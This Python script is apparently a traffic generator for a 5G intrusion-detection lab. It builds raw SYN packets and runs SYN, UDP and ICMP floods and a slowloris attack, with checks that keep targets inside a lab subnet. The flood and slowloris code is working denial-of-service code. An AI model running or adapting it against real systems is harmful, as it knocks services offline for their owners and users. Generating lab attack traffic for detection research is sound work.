#!/usr/bin/env python3
"""Controlled L3/L4/L7 traffic generator confined strictly to UERANSIM UE namespaces.

Must be executed inside a ueransim-* network namespace (where uesimtun0 exists)
targeting only the isolated 5G lab subnet (10.45.0.0/16).
"""

from __future__ import annotations

import argparse
import os
import random
import signal
import socket
import struct
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from net_utils import DEFAULT_DN_IP, get_ns_tun_ip, validate_lab_target

_STOP = False


def _handle_stop(_signum: int, _frame: object) -> None:
    global _STOP
    _STOP = True


def _checksum(data: bytes) -> int:
    if len(data) % 2:
        data += b"\x00"
    total = sum(struct.unpack(f"!{len(data) // 2}H", data))
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return (~total) & 0xFFFF


def _build_ip_tcp_syn(src_ip: str, dst_ip: str, sport: int, dport: int, seq: int) -> bytes:
    src_b = socket.inet_aton(src_ip)
    dst_b = socket.inet_aton(dst_ip)
    ip_header = struct.pack(
        "!BBHHHBBH4s4s",
        0x45,
        0,
        40,
        random.randint(1, 65535),
        0,
        64,
        socket.IPPROTO_TCP,
        0,
        src_b,
        dst_b,
    )
    tcp_no_csum = struct.pack(
        "!HHLLBBHHH",
        sport,
        dport,
        seq,
        0,
        5 << 4,
        0x02,  # SYN
        65535,
        0,
        0,
    )
    pseudo = struct.pack("!4s4sBBH", src_b, dst_b, 0, socket.IPPROTO_TCP, len(tcp_no_csum))
    tcp_csum = _checksum(pseudo + tcp_no_csum)
    tcp_header = struct.pack(
        "!HHLLBBHHH",
        sport,
        dport,
        seq,
        0,
        5 << 4,
        0x02,
        65535,
        tcp_csum,
        0,
    )
    return ip_header + tcp_header


def _build_icmp_echo(ident: int, seq: int, payload_size: int) -> bytes:
    payload = b"5GIDS" * ((payload_size // 5) + 1)
    payload = payload[:payload_size]
    hdr_no_csum = struct.pack("!BBHHH", 8, 0, 0, ident, seq & 0xFFFF)
    csum = _checksum(hdr_no_csum + payload)
    return struct.pack("!BBHHH", 8, 0, csum, ident, seq & 0xFFFF) + payload


def _paced_loop(rate_pps: int, duration_s: float, send_fn) -> int:
    sent = 0
    start = time.monotonic()
    interval = 1.0 / max(1, rate_pps)
    next_tick = start
    while not _STOP and (time.monotonic() - start) < duration_s:
        send_fn(sent)
        sent += 1
        next_tick += interval
        sleep_s = next_tick - time.monotonic()
        if sleep_s > 0.0005:
            time.sleep(sleep_s)
    return sent


def run_syn_flood(src_ip: str, dst_ip: str, port: int, rate_pps: int, duration_s: float, random_dport: bool) -> int:
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    try:
        def _send(i: int) -> None:
            sport = random.randint(1024, 65535)
            dport = random.randint(1, 65535) if random_dport else port
            pkt = _build_ip_tcp_syn(src_ip, dst_ip, sport, dport, i + 1)
            sock.sendto(pkt, (dst_ip, 0))

        return _paced_loop(rate_pps, duration_s, _send)
    finally:
        sock.close()


def run_udp_flood(dst_ip: str, port: int, rate_pps: int, duration_s: float, payload_bytes: int, random_dport: bool) -> int:
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = os.urandom(max(16, min(payload_bytes, 1200)))
    try:
        def _send(_i: int) -> None:
            dport = random.randint(1024, 65535) if random_dport else port
            sock.sendto(payload, (dst_ip, dport))

        return _paced_loop(rate_pps, duration_s, _send)
    finally:
        sock.close()


def run_icmp_flood(dst_ip: str, rate_pps: int, duration_s: float, payload_bytes: int) -> int:
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    ident = os.getpid() & 0xFFFF
    try:
        def _send(i: int) -> None:
            pkt = _build_icmp_echo(ident, i + 1, max(16, min(payload_bytes, 1200)))
            sock.sendto(pkt, (dst_ip, 0))

        return _paced_loop(rate_pps, duration_s, _send)
    finally:
        sock.close()


def run_slowloris(dst_ip: str, port: int, conns: int, duration_s: float) -> int:
    sockets: list[socket.socket] = []
    start = time.monotonic()

    def _open_partial(idx: int) -> socket.socket | None:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(2.0)
        try:
            s.connect((dst_ip, port))
            req = f"GET /?slow={idx} HTTP/1.1\r\nHost: {dst_ip}\r\nUser-Agent: 5G-Lab-Slowloris\r\n".encode()
            s.sendall(req)
            return s
        except OSError:
            s.close()
            return None

    for i in range(conns):
        if _STOP or (time.monotonic() - start) >= duration_s:
            break
        s = _open_partial(i)
        if s is not None:
            sockets.append(s)

    keepalives = 0
    try:
        while not _STOP and (time.monotonic() - start) < duration_s:
            alive: list[socket.socket] = []
            for idx, s in enumerate(sockets):
                if _STOP:
                    break
                try:
                    s.sendall(f"X-a: {keepalives}\r\n".encode())
                    alive.append(s)
                    keepalives += 1
                except OSError:
                    s.close()
                    reopened = _open_partial(idx)
                    if reopened is not None:
                        alive.append(reopened)
            sockets = alive
            while len(sockets) < conns and not _STOP and (time.monotonic() - start) < duration_s:
                reopened = _open_partial(len(sockets))
                if reopened is None:
                    break
                sockets.append(reopened)
            time.sleep(2.5)
    finally:
        for s in sockets:
            try:
                s.close()
            except OSError:
                pass
    return keepalives


def main() -> None:
    parser = argparse.ArgumentParser(description="Controlled 5G lab attack generator")
    parser.add_argument(
        "--attack",
        required=True,
        choices=["syn_flood", "udp_flood", "icmp_flood", "slowloris"],
    )
    parser.add_argument("--target", default=DEFAULT_DN_IP, help="Target IP inside 10.45.0.0/16")
    parser.add_argument("--port", type=int, default=8080, help="Target TCP/UDP port")
    parser.add_argument("--rate-pps", type=int, default=400, help="Packet rate per second")
    parser.add_argument("--payload-bytes", type=int, default=512, help="UDP/ICMP payload size")
    parser.add_argument("--conns", type=int, default=60, help="Concurrent sockets for slowloris")
    parser.add_argument("--duration", type=float, default=30.0, help="Duration in seconds")
    parser.add_argument("--random-dport", action="store_true", help="Vary destination port")
    args = parser.parse_args()

    signal.signal(signal.SIGTERM, _handle_stop)
    signal.signal(signal.SIGINT, _handle_stop)

    dst_ip = validate_lab_target(args.target)
    # Require uesimtun0 in current namespace so host interfaces are never used directly.
    src_ip = validate_lab_target(get_ns_tun_ip(None, iface="uesimtun0"))

    print(
        f"[attack_gen] attack={args.attack} src={src_ip} dst={dst_ip}:{args.port} "
        f"rate_pps={args.rate_pps} duration={args.duration}s",
        flush=True,
    )
    if args.attack == "syn_flood":
        count = run_syn_flood(src_ip, dst_ip, args.port, args.rate_pps, args.duration, args.random_dport)
    elif args.attack == "udp_flood":
        count = run_udp_flood(dst_ip, args.port, args.rate_pps, args.duration, args.payload_bytes, args.random_dport)
    elif args.attack == "icmp_flood":
        count = run_icmp_flood(dst_ip, args.rate_pps, args.duration, args.payload_bytes)
    else:
        count = run_slowloris(dst_ip, args.port, args.conns, args.duration)
    print(f"[attack_gen] finished src={src_ip} units_sent={count}", flush=True)


if __name__ == "__main__":
    main()
